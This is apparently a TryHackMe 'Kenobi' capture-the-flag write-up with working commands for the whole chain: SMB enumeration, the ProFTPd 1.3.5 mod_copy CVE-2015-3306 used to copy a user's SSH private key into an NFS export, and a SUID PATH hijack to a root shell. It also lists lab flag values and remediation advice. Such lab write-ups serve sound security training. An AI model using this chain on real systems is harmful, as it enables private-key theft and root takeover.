# Kenobi -- TryHackMe Writeup

**Difficulty:** Easy  
**Category:** Enumeration / NFS / CVE / Privilege Escalation

## Introduction

Kenobi is a service-enumeration box that chains three protocols into a foothold: an anonymous SMB share leaks information, ProFTPd 1.3.5's `mod_copy` (CVE-2015-3306) lets an unauthenticated attacker copy Kenobi's SSH private key to an NFS-exported directory, and mounting that NFS export retrieves the key for an SSH login as `kenobi`. Privilege escalation abuses a root-owned SUID binary, `/usr/bin/menu`, that calls system commands by bare name - a classic PATH hijack to root.

## Enumeration

### Nmap Scan

```bash
nmap -sV -p- -T4 10.66.168.127 -oN nmap-scan.txt
```

<img width="1920" height="958" alt="nmap-scan" src="images/01-nmap-scan.png" />

Open ports:

- **21/tcp** - ProFTPd 1.3.5
- **22/tcp** - OpenSSH 8.2p1 (Ubuntu)
- **80/tcp** - Apache httpd 2.4.41
- **111/tcp** - rpcbind (RPC #100000)
- **139/445 tcp** - Samba smbd 4.x
- **2049/tcp** - nfs (RPC #100003), plus mountd/nlockmgr on high dynamic ports

The combination of **Samba**, **rpcbind/NFS**, and an old **ProFTPd 1.3.5** is the whole room in one scan.

### SMB Enumeration

The nmap SMB scripts come back empty here (the legacy `smb-enum-*` scripts speak SMBv1, which this Samba 4.x host doesn't answer):

```bash
nmap -p139,445 --script=smb-enum-shares.nse,smb-enum-users.nse 10.66.168.127
```

<img width="1920" height="421" alt="smb-nmap-enum-empty" src="images/02-smb-nmap-enum-empty.png" />

`smbclient` negotiates a modern dialect and actually lists the shares:

```bash
smbclient -L //10.66.168.127
```

<img width="1920" height="574" alt="smbclient-shares" src="images/03-smbclient-shares.png" />

A non-default **anonymous** share stands out. Connecting with a null session and listing it reveals `log.txt`:

```bash
smbclient //10.66.168.127/anonymous
smb: \> ls
smb: \> get log.txt
```

<img width="1920" height="421" alt="anonymous-share-log" src="images/04-anonymous-share-log.png" />

`log.txt` is a ProFTPd/ssh-keygen log that confirms an RSA key was generated for the `kenobi` user and points at the FTP service and the key's home-directory path (`/home/kenobi/.ssh/id_rsa`) - the thread to pull next.

### NFS Enumeration (rpcbind)

Port 111 (rpcbind) means RPC services are registered; querying it shows NFS and lists the exports:

```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount 10.66.168.127
```

<img width="1473" height="836" alt="rpcbind-nfs-enum" src="images/05-rpcbind-nfs-enum.png" />

The server exports **`/var`** (`nfs-showmount: /var *`). That's writable in places and world-mountable - the staging ground for the SSH key.

## Foothold

### CVE-2015-3306 - ProFTPd 1.3.5 mod_copy

ProFTPd 1.3.5 ships with `mod_copy` enabled, which exposes the `SITE CPFR` / `SITE CPTO` commands **without authentication**.

```bash
searchsploit ProFTPd 1.3.5
```

<img width="1920" height="412" alt="searchsploit-proftpd" src="images/06-searchsploit-proftpd.png" />

```
msf > search ProFTPD 1.3.5
# exploit/unix/ftp/proftpd_modcopy_exec
```

<img width="1920" height="414" alt="msf-proftpd-modcopy" src="images/07-msf-proftpd-modcopy.png" />

#### How the exploit works

`mod_copy`'s `SITE CPFR` (copy-from) and `SITE CPTO` (copy-to) let a client copy any file the FTP service can read to any path it can write - and in 1.3.5 these run **pre-authentication**. Here we don't need code execution: we copy Kenobi's SSH private key out of his home directory into the NFS-exported `/var`, then read it over NFS. (The Metasploit module instead copies a PHP payload into the web root for RCE - same primitive, different target.)

Connect to FTP by hand and copy the key into the NFS export:

```bash
nc 10.66.168.127 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

<img width="1041" height="171" alt="ftp-copy-ssh-key" src="images/08-ftp-copy-ssh-key.png" />

`250 Copy successful` - the private key is now at `/var/tmp/id_rsa`, inside the exported `/var`.

### Mount NFS and grab the key

Mount the `/var` export locally and read the copied key:

```bash
mkdir -p mnt/KenobiNFS
sudo mount 10.66.168.127:/var mnt/KenobiNFS
cat mnt/KenobiNFS/tmp/id_rsa
```

<img width="1920" height="953" alt="mount-nfs-read-key" src="images/09-mount-nfs-read-key.png" />

### SSH in as kenobi

Save the key, lock its permissions, and log in:

```bash
nano private_key          # paste the id_rsa contents
chmod 600 private_key
ssh -i private_key kenobi@10.66.168.127
```

<img width="695" height="233" alt="ssh-as-kenobi" src="images/10-ssh-as-kenobi.png" />

That lands a shell as `kenobi`; the user flag is in `/home/kenobi/user.txt`.

## Privilege Escalation

### Finding the SUID binary

```bash
find / -type f -perm -4000 2>/dev/null
```

Among the standard SUID binaries, a non-standard one appears: **`/usr/bin/menu`** (owned by root).

<img width="1920" height="962" alt="suid-find" src="images/11-suid-find.png" />

Running it shows a simple menu that performs system-info actions:

<img width="1920" height="721" alt="menu-options" src="images/12-menu-options.png" />

Inspecting the binary shows it calls its commands by **bare name** - `curl -I localhost`, `uname -r`, `ifconfig` - not by absolute path:

<img width="363" height="200" alt="menu-shell-commands" src="images/13-menu-shell-commands.png" />

#### How the exploit works

`menu` is SUID root, and it runs `curl` (option 1) via a bare command name, so the shell resolves it through `$PATH`. By placing a fake `curl` earlier in `$PATH`, the root-privileged binary executes our file instead of the real `curl` - a **PATH hijack**. `setuid`-style helpers here don't need an exploit; the program handing control to `$PATH`-resolved commands is the whole flaw.

### Root

Create a fake `curl` that spawns a shell, put its directory first in `$PATH`, and run `menu`:

```bash
echo "/bin/sh" > /tmp/curl
chmod +x /tmp/curl
export PATH=/tmp:$PATH      # note the $ - keeps the real PATH too
/usr/bin/menu              # choose option 1 (status check -> calls curl)
```

<img width="904" height="406" alt="menu-path-hijack" src="images/14-menu-path-hijack.png" />

Option 1 runs `curl`, which now resolves to `/tmp/curl` -> `/bin/sh` as root. The root flag is in `/root/root.txt`.

> Tip: if you set `PATH=/tmp` (without `:$PATH`), the resulting root shell loses the normal commands (`ls: command not found`). Keep `:$PATH` on the end, or reset it in the root shell with `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`.

## Flag Capture

```
User flag: d0b0f3f53b6caa532a83915e19224899
Root flag: 177b3cd8562289f37382721c28381f02
```

## OWASP Top 10 (2025) Mapping

This room maps to **A03:2025 - Software Supply Chain Failures**. The foothold is an outdated third-party dependency - ProFTPd 1.3.5 with a published CVE (CVE-2015-3306) - left running on the host.

It also maps to **A02:2025 - Security Misconfiguration** on several fronts: an anonymous SMB share leaking a sensitive log, an NFS export (`/var`) that is world-mountable and writable enough to stage a stolen key, and a custom SUID binary that calls commands by bare name. The last is effectively **A05:2025 - Injection** territory too, since untrusted `$PATH` input steers a privileged program's execution.

## Defense / Remediation

- **Patch or remove ProFTPd mod_copy.** Upgrade past 1.3.5 or disable `mod_copy`; `SITE CPFR`/`CPTO` pre-auth file copy (CVE-2015-3306) is the entire foothold.
- **Lock down SMB shares.** Don't expose an anonymous share, and never leave sensitive logs (key-generation output, paths) readable without authentication.
- **Restrict NFS exports.** Export only what's needed, to specific hosts, with `root_squash` and read-only where possible. A world-mountable, writable `/var` let a stolen key be staged and retrieved.
- **Never ship SUID binaries that call commands by relative name.** `/usr/bin/menu` resolves `curl` through `$PATH`. Use absolute paths inside privileged programs, sanitize the environment, and drop the SUID bit if it isn't essential.
- **Protect private keys.** `kenobi`'s key was copyable off the box via FTP; keys should be `600`, owned by the user, and never reachable by other services.

## Lessons Learned

- **Chain services, don't tunnel-vision on one.** SMB (anonymous log) -> FTP (`mod_copy`) -> NFS (`/var` export) -> SSH key. No single service rooted the box; the path was the combination.
- **When nmap's SMB scripts come back empty, switch tools.** The legacy `smb-enum-*` scripts use SMBv1; `smbclient -L` / `enum4linux` negotiate modern dialects and actually list the shares.
- **rpcbind on 111 is a signpost to NFS.** `nfs-showmount` / `showmount -e` tells you exactly what's exported, and a writable export is a staging area for stolen files.
- **For SUID binaries, read how they call things.** A bare command name (`curl`, not `/usr/bin/curl`) means a PATH hijack; an absolute path does not. And keep `:$PATH` when prepending, or you break the shell you just won.

## Tools Used

- nmap
- smbclient
- searchsploit / Metasploit (`proftpd_modcopy_exec` reference)
- netcat (FTP mod_copy)
- NFS client (`mount -t nfs`, `showmount`)
- SSH
- find (SUID enumeration)
